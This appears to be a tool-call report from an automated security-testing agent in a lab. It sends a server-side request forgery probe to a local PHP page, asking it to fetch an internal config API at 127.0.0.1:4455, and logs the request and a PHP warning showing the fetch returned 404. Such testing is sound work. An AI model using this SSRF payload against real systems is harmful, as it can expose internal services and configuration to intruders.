# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: ssrf_probe_internal_api_config
- **Call ID**: 3EyfTgEdDLvm1ObZ92AShA3uzfX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/config
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (292 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 42
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fconfig
[info] remote 127.0.0.1:8081 is open
[info] dns: 170ns, connect: 231.676µs, server: 16.794226ms, total: 17.43072ms
[info] response: HTTP/1.1 200 OK (body size: 782)
[info] request packet [size:292] saved to /home/djx/yakit-projects/temp/http-request-3779370024.txt
[info] response packet [size:980] saved to /home/djx/yakit-projects/temp/http-response-9248240.txt
[info] response packet (980 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:28:59 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/config): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/config" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
